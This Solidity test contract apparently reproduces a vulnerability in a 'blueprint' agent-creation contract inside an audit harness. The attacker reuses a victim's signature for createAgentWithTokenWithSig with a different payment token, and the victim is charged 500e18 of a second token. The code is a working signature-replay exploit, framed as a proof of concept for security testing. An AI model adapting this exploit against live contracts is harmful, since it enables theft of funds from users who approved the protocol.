// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L07_r1 is ExhibitHarness {
    address victim;
    address attacker;
    MockERC20 evilToken;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        victim = vm.addr(0xA11CE);
        attacker = address(0xBEEF);
        evilToken = new MockERC20();

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.addPaymentAddress(address(evilToken));
        blueprint.setCreateAgentTokenCost(address(evilToken), 500e18);

        mockToken.mint(victim, 1000e18);
        evilToken.mint(victim, 1000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        evilToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(evilToken));

        bytes32 pid = keccak256("proj1");
        string memory proposal = "proposal";
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(victim);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url, address(mockToken), sig);

        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url, address(evilToken), sig);

        assertEq(evilToken.balanceOf(victim), 500e18, "victim not charged");
    }
}
